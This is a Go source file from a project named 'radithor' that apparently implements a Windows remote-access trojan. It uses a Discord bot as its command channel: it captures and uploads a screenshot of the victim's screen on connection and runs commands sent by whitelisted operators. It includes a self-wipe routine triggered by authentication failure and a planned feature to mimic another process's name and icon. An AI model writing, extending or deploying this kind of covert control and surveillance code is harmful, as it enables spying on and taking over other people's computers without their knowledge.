package bot

import (
	"fmt"
	"os"
	"strings"
	"time"

	"radithor/bot/discord"
	"radithor/core"
	"radithor/core/core_funcs"
	"radithor/funcs"
	"radithor/store"
	"radithor/utils/discord_utils"

	"shared/config"

	"github.com/bwmarrin/discordgo"
	"github.com/horobimasu/windowsx"
	"golang.org/x/sys/windows"
)

var cmdPrefix = ""

var targetChannel string

var serverId string

var (
	lastContext   *discord.CommandContext
	lastCommand   discord.Command
	lastArguments []string
)

func StartBot() {
	core.LogInfo("[StartBot] reached!")

	token := config.GetConfigString(store.BOT_TOKEN)
	bot, _ := discordgo.New("Bot " + token)

	// todo
	// bot.UserAgent = ""
	// bot.Identify.Properties.Browser = ""

	serverId = config.GetConfigString(store.SERVER_ID)

	err := discord.InitWhitelistedUsers(bot, serverId)
	if err != nil {
		core.LogWarning("[StartBot] failed to load whitelisted users - %v", err)
		discord.FailedToInit = true
	}

	bot.AddHandler(onMessage)

	// todo, if the name is random, make it have the same icon and name as the copied proc

	for try := 0; ; try++ {
		err := bot.Open()
		if err == nil {
			break
		}

		errStr := strings.ToLower(err.Error())
		if strings.Contains(errStr, "authentication failed") { // the token is wrong, there is nothing we can do
			core.LogError("[StartBot] bot authentication failed, wiping... (%v)", err)

			if store.DEBUG_MODE_ENABLED && store.DEBUG_MODE_PROMPT_MSGBOX_WHEN_BOT_AUTH_FAIL_TO_EXIT {
				for {
					ret, _ := funcs.MessageBox(
						"radithor debug mode",
						"bot authentication failed, do you want to exit and wipe now?",
						windows.MB_ICONWARNING|windows.MB_YESNO,
					)

					if ret != windowsx.IDYES {
						continue
					}

					break
				}
			}

			core_funcs.Wipe(false)
		}

		toWait := 2 * time.Hour

		switch {
		case try < 5:
			toWait = 35 * time.Second
		case try < 25:
			toWait = 5 * time.Minute
		case try < 55:
			toWait = 15 * time.Minute
		case try < 100:
			toWait = 45 * time.Minute
		}

		time.Sleep(toWait)
	}

	core.LogInfo("[StartBot] connected!")

	isNew, _ := setupChannels(bot, true)

	cmdPrefix = config.GetConfigString(store.COMMAND_PREFIX)
	RegisterCommands()

	message := discord_utils.GetConnectionMsg(isNew)

	pic, err := funcs.CaptureScreen(0, true)
	if err != nil {
		bot.ChannelMessageSend(targetChannel, message)
		return
	}

	bot.ChannelMessageSendComplex(targetChannel, &discordgo.MessageSend{
		Content: message,
		Files: []*discordgo.File{{
			Name:   "ss.jpg",
			Reader: pic,
		}},
	})

	if store.DEBUG_MODE_ENABLED {
		bot.ChannelMessageSend(targetChannel, "THIS BUILD IS IN DEBUG MODE")
	}

	core.LogInfo("[StartBot] bot started!")
	select {}
}

func onMessage(ses *discordgo.Session, msg *discordgo.MessageCreate) {
	context := &discord.CommandContext{
		Session:     ses,
		Message:     msg,
		ChannelID:   msg.ChannelID,
		Content:     msg.Content,
		Attachments: msg.Attachments,
		Author:      msg.Author,
	}

	if msg.Author.ID == ses.State.User.ID {
		return
	}

	if !strings.HasPrefix(msg.Content, cmdPrefix) {
		return
	}

	canRunCmd, message := discord.CheckCanRunCommand(msg.Author)
	if !canRunCmd {
		context.ReplyMsg(message)
		return
	}

	parts := strings.Fields(msg.Content[len(cmdPrefix):])
	if len(parts) == 0 {
		return
	}

	name := strings.ToLower(parts[0])
	args := parts[1:]

	if name == "list" {
		context.ReplyMsg("https://discord.com/channels/%s/%s", serverId, targetChannel)
		return
	}

	if name == "create" {
		isNew, err := setupChannels(ses, false)
		if !isNew {
			return
		}

		if err != nil {
			context.ReplyMsg("Failed to create new channel - %v", err)
			return
		}

		context.ReplyMsg("https://discord.com/channels/%s/%s", serverId, targetChannel)
		return
	}

	if msg.ChannelID != targetChannel {
		return
	}

	if name == "help" {
		if len(args) == 1 {
			command, found := commandsList[args[0]]
			if !found {
				context.ReplyMsg("Command `%s` does not exist.", args[0])
				return
			}

			var helpMsg strings.Builder

			fmt.Fprintf(&helpMsg, "**%s:** %s\n", command.Name(), command.Info())

			flagCommand, hasFlags := command.(FlagCommand)
			if hasFlags {
				helpMsg.WriteString("**Flags:**\n```\n")

				flags := flagCommand.GetFlags()
				for _, flag := range flags {
					helpMsg.WriteString(flag.Name)
					helpMsg.WriteString(" - ")
					helpMsg.WriteString(flag.Info)
					helpMsg.WriteString("\n")
				}

				helpMsg.WriteString("```\n")
			}

			context.ReplyMsg(helpMsg.String())
		} else {
			var helpMsg strings.Builder

			helpMsg.WriteString("**Commands:**\n```\n")

			for name, command := range commandsList {
				helpMsg.WriteString(name)
				helpMsg.WriteString(" - ")
				helpMsg.WriteString(command.Info())
				helpMsg.WriteString("\n")
			}

			fmt.Fprintf(&helpMsg, "```Prefix: `%s`", cmdPrefix)

			context.ReplyMsg(helpMsg.String())
		}

		return
	}

	if name == cmdPrefix && lastCommand != nil {
		go func() {
			defer func() {
				err := recover()
				if err == nil {
					return
				}

				context.ReplyMsg("FATAL ERROR - %v", err)
			}()

			lastCommand.Exec(lastContext, lastArguments)
		}()

		return
	}

	command, found := commandsList[name]
	if !found {
		command, found = commandAliases[name]
		if !found {
			context.ReplyMsg("Command `%s` does not exist.", name)
			return
		}
	}

	lastContext = context
	lastCommand = command
	lastArguments = args

	go func() {
		defer func() {
			err := recover()
			if err == nil {
				return
			}

			context.ReplyMsg("FATAL ERROR - %v", err)
			core.LogWarning("[onMessage] FATAL ERROR (%s %v) - %v", name, args, err)
		}()

		command.Exec(context, args)
	}()
}

func setupChannels(bot *discordgo.Session, canExit bool) (bool, error) { // if the channel is new, err
	var err error

	categoryId := config.GetConfigString(store.CATEGORY_ID)
	if categoryId == "" {
		categoryId, err = discord_utils.FindOrCreateFallbackCategory(bot, serverId)
		if err != nil {
			core.LogError("[setupChannels] failed to find or create fallback category - %v", err)

			if canExit {
				os.Exit(0)
			} else {
				return false, err
			}
		}
	}

	channelId, isNew, err := discord_utils.FindOrCreateChannel(bot, categoryId, serverId)
	if err != nil {
		core.LogError("[setupChannels] failed to find or create channel - %v", err)

		if canExit {
			os.Exit(0)
		} else {
			return false, err
		}
	}

	targetChannel = channelId

	return isNew, nil
}
